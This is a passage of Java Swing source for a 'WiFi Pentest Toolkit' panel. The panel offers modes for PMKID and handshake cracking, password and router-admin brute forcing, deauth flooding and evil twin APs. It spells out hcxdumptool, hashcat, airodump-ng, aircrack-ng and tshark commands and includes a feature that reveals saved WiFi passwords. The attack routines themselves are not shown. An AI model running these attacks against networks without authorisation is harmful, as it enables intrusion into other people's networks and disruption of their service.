package genesys.anvil_logic.modules.experiments;

import com.formdev.flatlaf.FlatClientProperties;

import javax.swing.*;
import javax.swing.border.Border;
import javax.swing.table.DefaultTableModel;
import java.awt.*;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.*;
import java.util.List;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import genesys.anvil_logic.modules.harness.harness_api_client;
import genesys.anvil_logic.modules.harness.harness_provider_config;
import genesys.anvil_logic.modules.harness.harness_provider_store;
import genesys.dependencies.ensure_my_tools_exist;

import static genesys.anvil_logic.modules.modding.app_bom_generator.bom_downloader.CONSOLE_FONT;
import static spawner.main_frame.*;

public class wifi_brute_panel {

    private static final String WORDLIST_DIR_KEY = "wifi_wordlist_dir";
    private static final Font MONO_FONT = new Font("Consolas", Font.PLAIN, 11);
    private static final Font LABEL_FONT = new Font(Font.SANS_SERIF, Font.BOLD, 12);
    private static final Font CAT_FONT = new Font(Font.SANS_SERIF, Font.BOLD, 11);
    private static final Dimension BTN_SIZE = new Dimension(150, 32);

    private static JTable networkTable;
    private static DefaultTableModel tableModel;
    private static JTextField ssidField, bssidField, wordlistDirField, intervalField, routerUrlField, adminUserField;
    private static JProgressBar attackProgress;
    private static JLabel statusLabel, routerInfoLabel, signalStrengthLabel;
    private static JComboBox<String> wordlistFileCombo, attackModeCombo;
    private static JButton scanBtn, startAttackBtn, stopBtn, grokRouterBtn, refreshWordlistBtn;
    private static JPanel attackConfigPanel, wordlistPanel;
    private static CardLayout attackConfigCards;
    private static JCheckBox deauthRepeatedCheckbox, evilTwinDhcpCheckbox;
    private static JTextField evilTwnSsidField, deauthTargetBssidField, deauthIntervalField;
    private static AtomicBoolean attackRunning = new AtomicBoolean(false);
    private static volatile Process currentProcess;
    private static String lastGateway = "";
    private static String lastRouterModel = "";

    // Local WiFi management
    private static DefaultListModel<String> savedProfileListModel;
    private static JList<String> savedProfileList;
    private static JTextField pingTargetField;
    private static JButton refreshProfilesBtn, forgetProfileBtn, viewPasswordsBtn, pingBtn;
    private static JTextArea localInfoArea;

    // Tool path constants (resolved from Resources directory)
    private static final String TOOL_HASHCAT =        getResourcesPath() + "networking" + File.separator + "pentest" + File.separator + "hashcat" + File.separator + "hashcat.exe";
    private static final String TOOL_AIRCRACK_DIR =   getResourcesPath() + "networking" + File.separator + "pentest" + File.separator + "aircrack-ng-1.7-win" + File.separator + "bin" + File.separator;
    private static final String TOOL_AIRODUMP_NG =    TOOL_AIRCRACK_DIR + "airodump-ng.exe";
    private static final String TOOL_AIREPLAY_NG =    TOOL_AIRCRACK_DIR + "aireplay-ng.exe";
    private static final String TOOL_HCDUMPTOOL_DIR = getResourcesPath() + "networking" + File.separator + "pentest" + File.separator + "hcxdumptool" + File.separator + "hcxdumptool-7.1.2" + File.separator;

    private static final boolean TOOL_HASHCAT_OK =       new File(TOOL_HASHCAT).exists();
    private static final boolean TOOL_AIRODUMP_OK =      new File(TOOL_AIRODUMP_NG).exists();
    private static final boolean TOOL_AIREPLAY_OK =      new File(TOOL_AIREPLAY_NG).exists();
    private static final boolean TOOL_HCDUMPTOOL_OK =    new File(TOOL_HCDUMPTOOL_DIR + "hcxdumptool.c").exists();

    // Column indices for network table
    private static final int COL_SSID = 0, COL_BSSID = 1, COL_SIGNAL = 2, COL_CHANNEL = 3,
                             COL_FREQ = 4, COL_ENCRYPTION = 5, COL_AUTH = 6, COL_BAND = 7, COL_RATES = 8;

    private static void styleBtn(JButton btn) {
        btn.setPreferredSize(BTN_SIZE);
        btn.putClientProperty(FlatClientProperties.STYLE,
            "borderColor: $Component.accentColor; foreground: $Component.accentColor");
    }

    private static JPanel titledPanel(String title) {
        JPanel p = new JPanel(new BorderLayout(4, 4));
        p.setBorder(BorderFactory.createTitledBorder(
            BorderFactory.createLineBorder(UIManager.getColor("Component.accentColor")),
            title, 0, 0, CAT_FONT, UIManager.getColor("Component.accentColor")));
        return p;
    }

    public static JPanel build_wifi_panel() {

        JPanel panel = new JPanel(new GridBagLayout());
        panel.setBorder(BorderFactory.createTitledBorder((Border) null, "WiFi Pentest Toolkit - Attack Modes", 0, 0, new Font(Font.SANS_SERIF, Font.BOLD, 14)));

        GridBagConstraints gbc = new GridBagConstraints();
        gbc.fill = GridBagConstraints.HORIZONTAL;
        gbc.insets = new Insets(3, 4, 3, 4);
        gbc.weightx = 1.0;

        // ===== Row 0: Scan + Status =====
        JPanel scanRow = new JPanel(new FlowLayout(FlowLayout.LEFT, 8, 0));
        scanRow.setOpaque(false);
        scanBtn = new JButton("Scan Networks");
        styleBtn(scanBtn);
        scanRow.add(scanBtn);
        signalStrengthLabel = new JLabel("Signal: --");
        signalStrengthLabel.setFont(LABEL_FONT);
        scanRow.add(signalStrengthLabel);
        statusLabel = new JLabel("Click Scan to list available WiFi networks");
        statusLabel.setFont(MONO_FONT);
        statusLabel.setForeground(Color.GRAY);
        scanRow.add(statusLabel);
        gbc.gridy = 0; gbc.weighty = 0.0;
        panel.add(scanRow, gbc);

        // ===== Row 0.5: Tool Readiness Bar =====
        gbc.gridy = 1; gbc.weighty = 0.0; gbc.fill = GridBagConstraints.HORIZONTAL;
        JPanel toolStatusRow = new JPanel(new FlowLayout(FlowLayout.LEFT, 10, 0));
        toolStatusRow.setOpaque(false);
        JLabel toolsLabel = new JLabel("Tools:");
        toolsLabel.setFont(LABEL_FONT);
        toolStatusRow.add(toolsLabel);

        Color okColor = new Color(0, 160, 0);
        Color missColor = Color.GRAY;
        Color srcOnly = Color.ORANGE;

        JLabel hashcatLabel = new JLabel(TOOL_HASHCAT_OK ? "hashcat: OK" : "hashcat: MISSING");
        hashcatLabel.setForeground(TOOL_HASHCAT_OK ? okColor : missColor);
        hashcatLabel.setFont(CONSOLE_FONT);
        hashcatLabel.setToolTipText(TOOL_HASHCAT_OK ? TOOL_HASHCAT : "hashcat.exe not found - download from https://hashcat.net/hashcat/");
        toolStatusRow.add(hashcatLabel);

        JLabel airodumpLabel = new JLabel(TOOL_AIRODUMP_OK ? "airodump-ng: OK" : "airodump-ng: MISSING");
        airodumpLabel.setForeground(TOOL_AIRODUMP_OK ? okColor : missColor);
        airodumpLabel.setFont(CONSOLE_FONT);
        airodumpLabel.setToolTipText(TOOL_AIRODUMP_OK ? TOOL_AIRODUMP_NG : "airodump-ng.exe not found in " + TOOL_AIRCRACK_DIR);
        toolStatusRow.add(airodumpLabel);

        JLabel aireplayLabel = new JLabel(TOOL_AIREPLAY_OK ? "aireplay-ng: OK" : "aireplay-ng: MISSING");
        aireplayLabel.setForeground(TOOL_AIREPLAY_OK ? okColor : missColor);
        aireplayLabel.setFont(CONSOLE_FONT);
        aireplayLabel.setToolTipText(TOOL_AIREPLAY_OK ? TOOL_AIREPLAY_NG : "aireplay-ng.exe not found - needed for deauth");
        toolStatusRow.add(aireplayLabel);

        JLabel hcxdumpLabel = new JLabel(TOOL_HCDUMPTOOL_OK ? "hcxdumptool: source" : "hcxdumptool: MISSING");
        hcxdumpLabel.setForeground(TOOL_HCDUMPTOOL_OK ? srcOnly : missColor);
        hcxdumpLabel.setFont(CONSOLE_FONT);
        hcxdumpLabel.setToolTipText(TOOL_HCDUMPTOOL_OK ? TOOL_HCDUMPTOOL_DIR + "\nSource-only - compile on Linux for PMKID capture" : "hcxdumptool source not found");
        toolStatusRow.add(hcxdumpLabel);

        JLabel osAdvLabel = new JLabel("Windows (Linux recommended for injection)");
        osAdvLabel.setForeground(Color.GRAY);
        osAdvLabel.setFont(new Font(Font.SANS_SERIF, Font.ITALIC, 10));
        toolStatusRow.add(osAdvLabel);

        panel.add(toolStatusRow, gbc);

        // ===== Row 2: Network Table =====
        String[] cols = {"SSID", "BSSID", "Signal%", "Ch", "Freq(MHz)", "Encryption", "Auth", "Band", "Rates"};
        tableModel = new DefaultTableModel(cols, 0) {
            public boolean isCellEditable(int r, int c) { return false; }
        };
        networkTable = new JTable(tableModel);
        networkTable.setFont(MONO_FONT);
        networkTable.setRowHeight(20);
        networkTable.getTableHeader().setFont(new Font(Font.SANS_SERIF, Font.BOLD, 10));
        networkTable.setAutoResizeMode(JTable.AUTO_RESIZE_LAST_COLUMN);
        networkTable.getColumnModel().getColumn(COL_SSID).setPreferredWidth(130);
        networkTable.getColumnModel().getColumn(COL_BSSID).setPreferredWidth(120);
        networkTable.getColumnModel().getColumn(COL_RATES).setPreferredWidth(100);
        networkTable.getSelectionModel().addListSelectionListener(e -> {
            if (!e.getValueIsAdjusting()) {
                int row = networkTable.getSelectedRow();
                if (row >= 0) {
                    ssidField.setText(tableModel.getValueAt(row, COL_SSID).toString());
                    bssidField.setText(tableModel.getValueAt(row, COL_BSSID).toString());
                    deauthTargetBssidField.setText(tableModel.getValueAt(row, COL_BSSID).toString());
                    evilTwnSsidField.setText(tableModel.getValueAt(row, COL_SSID).toString());
                }
            }
        });
        JScrollPane tableScroll = new JScrollPane(networkTable);
        tableScroll.setPreferredSize(new Dimension(700, 150));
        JPanel tablePanel = titledPanel("Available Networks (click row to select target)");
        tablePanel.add(tableScroll, BorderLayout.CENTER);
        gbc.gridy = 2; gbc.weighty = 0.4; gbc.fill = GridBagConstraints.BOTH;
        panel.add(tablePanel, gbc);

        // ===== Row 3: Target Selection + Router Info =====
        gbc.gridy = 3; gbc.weighty = 0.0; gbc.fill = GridBagConstraints.HORIZONTAL;
        JPanel targetRow = new JPanel(new GridBagLayout());
        targetRow.setOpaque(false);
        GridBagConstraints tc = new GridBagConstraints();
        tc.fill = GridBagConstraints.HORIZONTAL; tc.insets = new Insets(2, 4, 2, 4);

        tc.gridx = 0; tc.weightx = 0.0;
        targetRow.add(new JLabel("SSID:"), tc);
        tc.gridx = 1; tc.weightx = 0.3;
        ssidField = new JTextField(16);
        targetRow.add(ssidField, tc);
        tc.gridx = 2; tc.weightx = 0.0;
        targetRow.add(new JLabel("BSSID:"), tc);
        tc.gridx = 3; tc.weightx = 0.3;
        bssidField = new JTextField(17);
        bssidField.setEditable(false);
        targetRow.add(bssidField, tc);
        tc.gridx = 4; tc.weightx = 1.0;
        routerInfoLabel = new JLabel("Router: click Scan");
        routerInfoLabel.setFont(MONO_FONT);
        routerInfoLabel.setForeground(Color.GRAY);
        targetRow.add(routerInfoLabel, tc);
        tc.gridx = 5; tc.weightx = 0.0;
        grokRouterBtn = new JButton("Grok Vulns");
        grokRouterBtn.setPreferredSize(new Dimension(110, 28));
        grokRouterBtn.putClientProperty(FlatClientProperties.STYLE,
            "borderColor: $Component.accentColor; foreground: $Component.accentColor");
        targetRow.add(grokRouterBtn, tc);
        panel.add(targetRow, gbc);

        // ===== Row 4: Attack Mode Selection + Config =====
        gbc.gridy = 4; gbc.weighty = 0.0;
        JPanel attackRow = new JPanel(new GridBagLayout());
        attackRow.setOpaque(false);
        GridBagConstraints ac = new GridBagConstraints();
        ac.fill = GridBagConstraints.BOTH; ac.insets = new Insets(2, 4, 2, 4);

        // Left: mode selector
        ac.gridx = 0; ac.weightx = 0.25; ac.weighty = 1.0;
        JPanel selectorPanel = titledPanel("Attack Mode");
        selectorPanel.setLayout(new BorderLayout());
        String[] modes = {
            "Select attack mode...",
            "PMKID Crack (hashcat)",
            "Handshake Capture",
            "Packet Sniffing",
            "Brute Force (WiFi Password)",
            "Brute Force (Router Admin)",
            "De-auth Flooding",
            "Evil Twin AP",
            "Transition Mode Detection"
        };
        attackModeCombo = new JComboBox<>(modes);
        attackModeCombo.setFont(CAT_FONT);
        selectorPanel.add(attackModeCombo, BorderLayout.NORTH);

        // Quick info label below selector
        JTextPane infoPane = new JTextPane();
        infoPane.setContentType("text/html");
        infoPane.setEditable(false);
        infoPane.setBackground(UIManager.getColor("Panel.background"));
        infoPane.setText("<html><body style='font-family: SansSerif; font-size: 10px; padding: 2px;'>" +
            "<b>PMKID:</b> hashcat=" + (TOOL_HASHCAT_OK ? "OK" : "MISS") + " hcxdumptool=source(Linux)<br>" +
            "<b>Handshake:</b> airodump-ng=" + (TOOL_AIRODUMP_OK ? "OK" : "MISS") + " crack=hashcat-2500<br>" +
            "<b>Sniffing:</b> Requires Npcap + tshark (not bundled)<br>" +
            "<b>Brute Force:</b> Uses netsh built-in (Windows only)<br>" +
            "<b>De-auth:</b> aireplay-ng=" + (TOOL_AIREPLAY_OK ? "OK" : "MISS") + " (Linux recommended)<br>" +
            "<b>Evil Twin:</b> Uses netsh hostednetwork (Admin req)<br>" +
            "<b>Transition:</b> Detects 802.11r/k/v -> PMKID ready</body></html>");
        selectorPanel.add(new JScrollPane(infoPane), BorderLayout.CENTER);
        attackRow.add(selectorPanel, ac);

        // Right: attack config cards
        ac.gridx = 1; ac.weightx = 0.75;
        attackConfigCards = new CardLayout();
        attackConfigPanel = new JPanel(attackConfigCards);
        attackConfigPanel.setBorder(BorderFactory.createTitledBorder(
            BorderFactory.createLineBorder(UIManager.getColor("Component.accentColor")),
            "Attack Configuration", 0, 0, CAT_FONT,
            UIManager.getColor("Component.accentColor")));

        // Build config cards
        attackConfigPanel.add(emptyConfig("Select an attack mode above"), "select");
        attackConfigPanel.add(buildPmkidConfig(), "pmkid");
        attackConfigPanel.add(buildHandshakeConfig(), "handshake");
        attackConfigPanel.add(buildSniffingConfig(), "sniff");
        attackConfigPanel.add(buildBruteForceConfig(), "brute");
        attackConfigPanel.add(buildRouterBruteConfig(), "router_brute");
        attackConfigPanel.add(buildDeauthConfig(), "deauth");
        attackConfigPanel.add(buildEvilTwinConfig(), "evil_twin");
        attackConfigPanel.add(buildTransitionConfig(), "transition");
        attackConfigCards.show(attackConfigPanel, "select");

        attackModeCombo.addActionListener(e -> showAttackConfig());
        attackRow.add(attackConfigPanel, ac);
        panel.add(attackRow, gbc);

        // ===== Row 5: Bottom Controls =====
        gbc.gridy = 5; gbc.weighty = 0.0;
        JPanel bottomPanel = new JPanel(new GridBagLayout());
        bottomPanel.setOpaque(false);
        GridBagConstraints boc = new GridBagConstraints();
        boc.fill = GridBagConstraints.HORIZONTAL; boc.insets = new Insets(2, 4, 2, 4);

        wordlistPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 6, 0));
        wordlistPanel.setOpaque(false);
        wordlistPanel.add(new JLabel("Wordlist Dir:"));
        wordlistDirField = new JTextField(20);
        String cachedDir = cacheManager.read_from_cache(WORDLIST_DIR_KEY);
        if (cachedDir != null) wordlistDirField.setText(cachedDir);
        wordlistDirField.setToolTipText("Directory containing .txt dictionary files");
        wordlistPanel.add(wordlistDirField);
        JButton browseDir = new JButton("Browse");
        browseDir.setPreferredSize(new Dimension(90, 28));
        browseDir.putClientProperty(FlatClientProperties.STYLE,
            "borderColor: $Component.accentColor; foreground: $Component.accentColor");
        browseDir.addActionListener(e -> {
            JFileChooser fc = new JFileChooser();
            fc.setFileSelectionMode(JFileChooser.DIRECTORIES_ONLY);
            fc.setDialogTitle("Select wordlist directory");
            String cur = wordlistDirField.getText().trim();
            if (!cur.isEmpty()) { File cf = new File(cur); if (cf.exists()) fc.setCurrentDirectory(cf); }
            if (fc.showOpenDialog(panel) == JFileChooser.APPROVE_OPTION) {
                String path = fc.getSelectedFile().getAbsolutePath();
                wordlistDirField.setText(path);
                cacheManager.write_to_cache(WORDLIST_DIR_KEY, path);
                refreshWordlists();
            }
        });
        wordlistPanel.add(browseDir);
        refreshWordlistBtn = new JButton("Refresh");
        refreshWordlistBtn.setPreferredSize(new Dimension(90, 28));
        refreshWordlistBtn.putClientProperty(FlatClientProperties.STYLE,
            "borderColor: $Component.accentColor; foreground: $Component.accentColor");
        refreshWordlistBtn.addActionListener(e -> refreshWordlists());
        wordlistPanel.add(refreshWordlistBtn);
        wordlistPanel.add(new JLabel("Wordlist:"));
        wordlistFileCombo = new JComboBox<>();
        wordlistFileCombo.setPreferredSize(new Dimension(120, 26));
        wordlistPanel.add(wordlistFileCombo);
        wordlistPanel.setVisible(false);
        boc.gridx = 0; boc.gridy = 0; boc.gridwidth = 5; boc.weightx = 0.5;
        bottomPanel.add(wordlistPanel, boc);

        boc.gridx = 5; boc.gridwidth = 1; boc.weightx = 0.0;
        bottomPanel.add(new JLabel("Interval (ms):"), boc);
        boc.gridx = 6; boc.weightx = 0.1;
        intervalField = new JTextField("500", 5);
        intervalField.setToolTipText("Delay between attempts (ms)");
        bottomPanel.add(intervalField, boc);

        // Action buttons
        boc.gridx = 7; boc.weightx = 0.0;
        JPanel actionBtns = new JPanel(new FlowLayout(FlowLayout.RIGHT, 4, 0));
        actionBtns.setOpaque(false);
        startAttackBtn = new JButton("Start Attack");
        startAttackBtn.setPreferredSize(new Dimension(130, 32));
        startAttackBtn.setBackground(new Color(180, 40, 40));
        startAttackBtn.putClientProperty(FlatClientProperties.STYLE,
            "borderColor: #B42828; foreground: #FFFFFF; background: #B42828");
        actionBtns.add(startAttackBtn);
        stopBtn = new JButton("Stop");
        stopBtn.setPreferredSize(new Dimension(80, 32));
        stopBtn.putClientProperty(FlatClientProperties.STYLE,
            "borderColor: $Component.accentColor; foreground: $Component.accentColor");
        stopBtn.setEnabled(false);
        actionBtns.add(stopBtn);
        bottomPanel.add(actionBtns, boc);

        // Progress bar - second row
        boc.gridx = 0; boc.gridy = 1; boc.gridwidth = 8; boc.weightx = 1.0;
        attackProgress = new JProgressBar(0, 100);
        attackProgress.setStringPainted(true);
        attackProgress.setValue(0);
        attackProgress.setString("Ready");
        attackProgress.setPreferredSize(new Dimension(200, 20));
        bottomPanel.add(attackProgress, boc);

        panel.add(bottomPanel, gbc);

        // ===== Row 6: Local WiFi Management =====
        gbc.gridy = 6; gbc.weighty = 0.0; gbc.fill = GridBagConstraints.BOTH;
        JPanel localPanel = new JPanel(new GridBagLayout());
        localPanel.setBorder(BorderFactory.createTitledBorder(
            BorderFactory.createLineBorder(UIManager.getColor("Component.accentColor")),
            "Local WiFi Management", 0, 0, CAT_FONT,
            UIManager.getColor("Component.accentColor")));
        GridBagConstraints lc = new GridBagConstraints();
        lc.fill = GridBagConstraints.BOTH; lc.insets = new Insets(2, 4, 2, 4);

        // Left: saved profiles list
        lc.gridx = 0; lc.gridy = 0; lc.weightx = 0.35; lc.weighty = 1.0;
        JPanel profilePanel = new JPanel(new BorderLayout(4, 4));
        profilePanel.setBorder(BorderFactory.createTitledBorder("Saved Profiles"));
        savedProfileListModel = new DefaultListModel<>();
        savedProfileList = new JList<>(savedProfileListModel);
        savedProfileList.setFont(MONO_FONT);
        savedProfileList.setToolTipText("Double-click to view password");
        JScrollPane profileScroll = new JScrollPane(savedProfileList);
        profileScroll.setPreferredSize(new Dimension(180, 100));
        profilePanel.add(profileScroll, BorderLayout.CENTER);
        JPanel profileBtnRow = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 2));
        profileBtnRow.setOpaque(false);
        refreshProfilesBtn = new JButton("Refresh");
        refreshProfilesBtn.setPreferredSize(new Dimension(90, 26));
        refreshProfilesBtn.putClientProperty(FlatClientProperties.STYLE,
            "borderColor: $Component.accentColor; foreground: $Component.accentColor");
        profileBtnRow.add(refreshProfilesBtn);
        forgetProfileBtn = new JButton("Forget");
        forgetProfileBtn.setPreferredSize(new Dimension(90, 26));
        forgetProfileBtn.putClientProperty(FlatClientProperties.STYLE,
            "borderColor: $Component.accentColor; foreground: $Component.accentColor");
        profileBtnRow.add(forgetProfileBtn);
        viewPasswordsBtn = new JButton("Show All Passwords");
        viewPasswordsBtn.setPreferredSize(new Dimension(140, 26));
        viewPasswordsBtn.putClientProperty(FlatClientProperties.STYLE,
            "borderColor: $Component.accentColor; foreground: $Component.accentColor");
        profileBtnRow.add(viewPasswordsBtn);
        profilePanel.add(profileBtnRow, BorderLayout.SOUTH);
        localPanel.add(profilePanel, lc);

        // Right: local info + ping
        lc.gridx = 1; lc.weightx = 0.65; lc.weighty = 1.0;
        JPanel infoPanel = new JPanel(new BorderLayout(4, 4));
        infoPanel.setBorder(BorderFactory.createTitledBorder("Local Info & Ping"));

        localInfoArea = new JTextArea(5, 40);
        localInfoArea.setEditable(false);
        localInfoArea.setFont(MONO_FONT);
        localInfoArea.setText("Click 'Refresh' to list saved profiles.\nDouble-click a profile to view its password.\nUse 'Ping' to test connectivity to any host.");
        JScrollPane infoScroll = new JScrollPane(localInfoArea);
        infoPanel.add(infoScroll, BorderLayout.CENTER);

        JPanel pingRow = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 2));
        pingRow.setOpaque(false);
        pingRow.add(new JLabel("Ping:"));
        pingTargetField = new JTextField("8.8.8.8", 14);
        pingTargetField.setToolTipText("Hostname or IP address to ping");
        pingRow.add(pingTargetField);
        pingBtn = new JButton("Ping");
        pingBtn.setPreferredSize(new Dimension(80, 26));
        pingBtn.putClientProperty(FlatClientProperties.STYLE,
            "borderColor: $Component.accentColor; foreground: $Component.accentColor");
        pingRow.add(pingBtn);
        infoPanel.add(pingRow, BorderLayout.SOUTH);
        localPanel.add(infoPanel, lc);

        panel.add(localPanel, gbc);

        // ===== Row 7: Spacer =====
        gbc.gridy = 7; gbc.weighty = 1.0; gbc.fill = GridBagConstraints.BOTH;
        panel.add(new JPanel(), gbc);

        // ===== Actions =====
        scanBtn.addActionListener(e -> scanNetworks());
        grokRouterBtn.addActionListener(e -> queryGrokRouterVulns());
        startAttackBtn.addActionListener(e -> startSelectedAttack());
        stopBtn.addActionListener(e -> stopAttack());
        refreshProfilesBtn.addActionListener(e -> listSavedNetworks());
        forgetProfileBtn.addActionListener(e -> forgetSelectedNetwork());
        viewPasswordsBtn.addActionListener(e -> showAllPasswords());
        pingBtn.addActionListener(e -> pingTarget());
        savedProfileList.addMouseListener(new java.awt.event.MouseAdapter() {
            public void mouseClicked(java.awt.event.MouseEvent evt) {
                if (evt.getClickCount() == 2) {
                    String sel = savedProfileList.getSelectedValue();
                    if (sel != null) showProfilePassword(sel);
                }
            }
        });

        // Initial loading
        refreshWordlists();
        SwingUtilities.invokeLater(() -> {
            listSavedNetworks();
            appendToLog("[WIFI] === Tool Readiness ===\n", "info");
            appendToLog("[WIFI] hashcat: " + (TOOL_HASHCAT_OK ? "[OK] " + TOOL_HASHCAT : "[MISSING]") + "\n", TOOL_HASHCAT_OK ? "result" : "error");
            appendToLog("[WIFI] airodump-ng: " + (TOOL_AIRODUMP_OK ? "[OK] " + TOOL_AIRODUMP_NG : "[MISSING]") + "\n", TOOL_AIRODUMP_OK ? "result" : "error");
            appendToLog("[WIFI] aireplay-ng: " + (TOOL_AIREPLAY_OK ? "[OK] " + TOOL_AIREPLAY_NG : "[MISSING]") + "\n", TOOL_AIREPLAY_OK ? "result" : "error");
            appendToLog("[WIFI] hcxdumptool: " + (TOOL_HCDUMPTOOL_OK ? "[SOURCE] " + TOOL_HCDUMPTOOL_DIR : "[MISSING]") + " (Linux-only, compile from source)\n", TOOL_HCDUMPTOOL_OK ? "info" : "error");
            appendToLog("[WIFI] For full wireless pentesting, Linux + Alfa AWUS036ACH is strongly recommended.\n", "info");
        });

        return panel;
    }

    // ===== Config Panel Builders =====

    private static JPanel emptyConfig(String msg) {
        JPanel p = new JPanel(new BorderLayout());
        JLabel l = new JLabel(msg, SwingConstants.CENTER);
        l.setFont(MONO_FONT); l.setForeground(Color.GRAY);
        p.add(l, BorderLayout.CENTER);
        return p;
    }

    private static String getResourcesPath() {
        return ensure_my_tools_exist.resourcesHome();
    }

    private static JPanel buildPmkidConfig() {
        JPanel p = new JPanel(new GridBagLayout());
        GridBagConstraints c = new GridBagConstraints();
        c.fill = GridBagConstraints.HORIZONTAL; c.insets = new Insets(3, 4, 3, 4); c.weightx = 1.0;
        c.gridx = 0; c.gridy = 0;
        p.add(new JLabel("PMKID Attack - requires hcxdumptool + hashcat"), c);
        c.gridy = 1;
        p.add(new JLabel("1. Capture: hcxdumptool -o capture.pcapng -i <interface>"), c);
        c.gridy = 2;
        p.add(new JLabel("2. Convert: hcxpcapngtool -o hash.txt capture.pcapng"), c);
        c.gridy = 3;
        p.add(new JLabel("3. Crack: hashcat -m 16800 hash.txt wordlist.txt"), c);
        c.gridy = 4;
        JLabel toolHint = new JLabel("<html><small>Why: hcxdumptool captures PMKID frames from WPA handshakes. hashcat cracks the captured hash (mode 16800).<br>"
            + "hashcat: " + (TOOL_HASHCAT_OK ? "[FOUND] " + TOOL_HASHCAT : "[MISSING] Place hashcat.exe in Resources/networking/pentest/hashcat/") + "<br>"
            + "hcxdumptool: " + (TOOL_HCDUMPTOOL_OK ? "[SOURCE] " + TOOL_HCDUMPTOOL_DIR : "[MISSING] hcxdumptool source not found - download from https://github.com/ZerBea/hcxdumptool") + "<br>"
            + "Note: hcxdumptool requires Linux to compile and run (monitor mode + raw socket access)</small></html>");
        toolHint.setForeground(Color.GRAY);
        p.add(toolHint, c);
        return p;
    }

    private static JPanel buildHandshakeConfig() {
        JPanel p = new JPanel(new GridBagLayout());
        GridBagConstraints c = new GridBagConstraints();
        c.fill = GridBagConstraints.HORIZONTAL; c.insets = new Insets(3, 4, 3, 4); c.weightx = 1.0;
        c.gridx = 0; c.gridy = 0;
        p.add(new JLabel("Handshake Capture - requires airodump-ng or tshark"), c);
        c.gridy = 1;
        p.add(new JLabel("Method 1: airodump-ng -c <ch> --bssid <BSSID> -w capture wlan0mon"), c);
        c.gridy = 2;
        p.add(new JLabel("Method 2: tshark -i <iface> -w capture.pcap -f \"wlan addr1 <BSSID>\""), c);
        c.gridy = 3;
        p.add(new JLabel("Method 3: Use de-auth to force reconnection and capture handshake"), c);
        c.gridy = 4;
        p.add(new JLabel("Crack: aircrack-ng -w wordlist.txt capture.cap"), c);
        c.gridy = 5;
        JLabel toolHint = new JLabel("<html><small>Why: airodump-ng monitors wireless traffic and captures the 4-way handshake. tshark/Wireshark captures raw frames. aircrack-ng cracks offline.<br>"
            + "airodump-ng: " + (TOOL_AIRODUMP_OK ? "[FOUND] " + TOOL_AIRODUMP_NG : "[MISSING]") + "<br>"
            + "aireplay-ng: " + (TOOL_AIREPLAY_OK ? "[FOUND] " + TOOL_AIREPLAY_NG : "[MISSING]") + "<br>"
            + "aircrack-ng.exe (console) is missing from this release; use hashcat for cracking (mode 2500)<br>"
            + "tshark.exe not bundled - install Wireshark separately for packet capture<br>"
            + "Note: airodup-ng/aireplay-ng need monitor mode (requires compatible adapter)</small></html>");
        toolHint.setForeground(Color.GRAY);
        p.add(toolHint, c);
        return p;
    }

    private static JPanel buildSniffingConfig() {
        JPanel p = new JPanel(new GridBagLayout());
        GridBagConstraints c = new GridBagConstraints();
        c.fill = GridBagConstraints.HORIZONTAL; c.insets = new Insets(3, 4, 3, 4); c.weightx = 1.0;
        c.gridx = 0; c.gridy = 0;
        p.add(new JLabel("Packet Sniffing - requires Npcap/WinPcap + tshark or Wireshark"), c);
        c.gridy = 1;
        p.add(new JLabel("Capture all: tshark -i <iface> -w capture.pcap"), c);
        c.gridy = 2;
        p.add(new JLabel("Filter BSSID: tshark -i <iface> -w capture.pcap -f \"wlan addr1 <BSSID>\""), c);
        c.gridy = 3;
        p.add(new JLabel("Analyze: tshark -r capture.pcap -Y \"wlan.fc.type_subtype == 0x08\""), c);
        c.gridy = 4;
        JLabel toolHint = new JLabel("<html><small>Why: tshark captures and analyzes wireless packets in real-time. Npcap provides the low-level packet driver for promiscuous mode.<br>"
            + "tshark.exe not bundled - download from https://www.wireshark.org/ and place in Resources/<br>"
            + "Npcap required: https://npcap.com/ - install before using packet capture</small></html>");
        toolHint.setForeground(Color.GRAY);
        p.add(toolHint, c);
        return p;
    }

    private static JPanel buildBruteForceConfig() {
        JPanel p = new JPanel(new GridBagLayout());
        GridBagConstraints c = new GridBagConstraints();
        c.fill = GridBagConstraints.HORIZONTAL; c.insets = new Insets(3, 4, 3, 4); c.weightx = 1.0;
        c.gridx = 0; c.gridy = 0;
        p.add(new JLabel("WiFi Password Brute Force - uses netsh to try passwords"), c);
        c.gridy = 1;
        p.add(new JLabel("Select wordlist file from dropdown. Uses WPA2PSK AES profile."), c);
        c.gridy = 2;
        p.add(new JLabel("Verified by checking if Windows reports 'connected' state on target SSID."), c);
        if (TOOL_HASHCAT_OK) {
            c.gridy = 3;
            JLabel hcNote = new JLabel("For offline cracking of captured handshakes: hashcat -m 2500 hash.txt wordlist.txt");
            hcNote.setFont(CONSOLE_FONT); hcNote.setForeground(Color.GRAY);
            p.add(hcNote, c);
        }
        return p;
    }

    private static JPanel buildRouterBruteConfig() {
        JPanel p = new JPanel(new GridBagLayout());
        GridBagConstraints c = new GridBagConstraints();
        c.fill = GridBagConstraints.HORIZONTAL; c.insets = new Insets(3, 4, 3, 4); c.weightx = 1.0;
        c.gridx = 0; c.gridy = 0; c.weightx = 0.0;
        p.add(new JLabel("Router Admin URL:"), c);
        c.gridx = 1; c.weightx = 1.0;
        routerUrlField = new JTextField("http://192.168.1.1");
        p.add(routerUrlField, c);
        c.gridx = 0; c.gridy = 1; c.weightx = 0.0;
        p.add(new JLabel("Admin Username:"), c);
        c.gridx = 1; c.weightx = 1.0;
        adminUserField = new JTextField("admin");
        p.add(adminUserField, c);
        c.gridx = 0; c.gridy = 2; c.gridwidth = 2;
        JLabel note = new JLabel("Attempts common admin passwords via HTTP POST to login endpoint");
        note.setFont(MONO_FONT); note.setForeground(Color.GRAY);
        p.add(note, c);
        return p;
    }

    private static JPanel buildDeauthConfig() {
        JPanel p = new JPanel(new GridBagLayout());
        GridBagConstraints c = new GridBagConstraints();
        c.fill = GridBagConstraints.HORIZONTAL; c.insets = new Insets(3, 4, 3, 4); c.weightx = 1.0;
        c.gridx = 0; c.gridy = 0; c.weightx = 0.0;
        p.add(new JLabel("Target BSSID:"), c);
        c.gridx = 1; c.weightx = 1.0;
